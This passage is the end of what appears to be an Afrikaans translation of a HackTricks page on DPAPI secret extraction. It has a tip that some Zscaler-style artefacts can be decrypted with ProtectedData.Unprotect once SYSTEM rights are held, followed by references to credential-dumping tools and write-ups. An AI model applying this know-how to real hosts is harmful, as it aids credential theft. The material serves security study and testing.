> WENK: die ander geënkripteerde artefakte (`*.mtt`, `*.mtp`, `*.mtc`, `*.ztc`) word met DPAPI beskerm **sonder** entropie (`16` nulgrepe). Hulle kan dus direk met `ProtectedData.Unprotect` gedekripteer word sodra SYSTEM-regte verkry is.

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Synacktiv – Moet jy jou zero trust vertrou? Omseiling van Zscaler-houdingkontroles](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [2] [DPAPI-geheime. Sekuriteitsontleding en dataherwinning in DPAPI](https://www.passcape.com/index.php?section=docsys&cmd=details&id=28#13)
- [3] [Lees van DPAPI-geënkripteerde geheime met Mimikatz en C++](https://www.ired.team/offensive-security/credential-access-and-credential-dumping/reading-dpapi-encrypted-secrets-with-mimikatz-and-c++#using-dpapis-to-encrypt-decrypt-data-in-c)
- [4] [CVE-2023-36004 - Windows DPAPI (Data Protection Application Programming Interface)-spoofingkwesbaarheid](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2023-36004)
- [5] [Verbetering van die sekuriteit van Chrome-koekies op Windows](https://security.googleblog.com/2024/07/improving-security-of-chrome-cookies-on.html)
- [6] [EntropyCapture: Eenvoudige onttrekking van opsionele DPAPI-entropie](https://specterops.io/blog/2022/05/18/entropycapture-simple-extraction-of-dpapi-optional-entropy/)
- [7] [hashcat v6.2.6-vrystellingsnotas](https://github.com/Hashcat/Hashcat/releases/tag/v6.2.6)
- [8] [DPAPISnoop – GitHub-bewaarplek](https://github.com/Leftp/DPAPISnoop)
- [9] [DonPAPI 2.0.1 – PyPI-projekbladsy](https://pypi.org/project/donpapi/2.0.0/)
- [10] [Impacket – dpapi.py](https://github.com/fortra/impacket)
- [11] [HTB Puppy: misbruik van AD-ACL’s, kraak van KeePassXC Argon2 en DPAPI-dekripsie tot by DC-administrateur](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [12] [GhostPack SharpDPAPI/SharpChrome – Gebruik en opsies](https://github.com/GhostPack/SharpDPAPI)
- [13] [CyberStrikeAI in die natuur: die gebruik van KI in werklike aanvalle op organisasies](https://securelist.com/tr/cyberstrikeai-attacks/121715)
- [14] [Microsoft Learn - Berg geënkripteerde verslagbedienerdata](https://learn.microsoft.com/en-us/sql/reporting-services/install-windows/ssrs-encryption-keys-store-encrypted-report-server-data?view=sql-server-ver16)
- [15] [Microsoft Learn - RSReportServer.config-konfigurasielêer](https://learn.microsoft.com/en-us/sql/reporting-services/report-server/rsreportserver-config-configuration-file?view=sql-server-ver17)

{{#include ../../banners/hacktricks-training.md}}
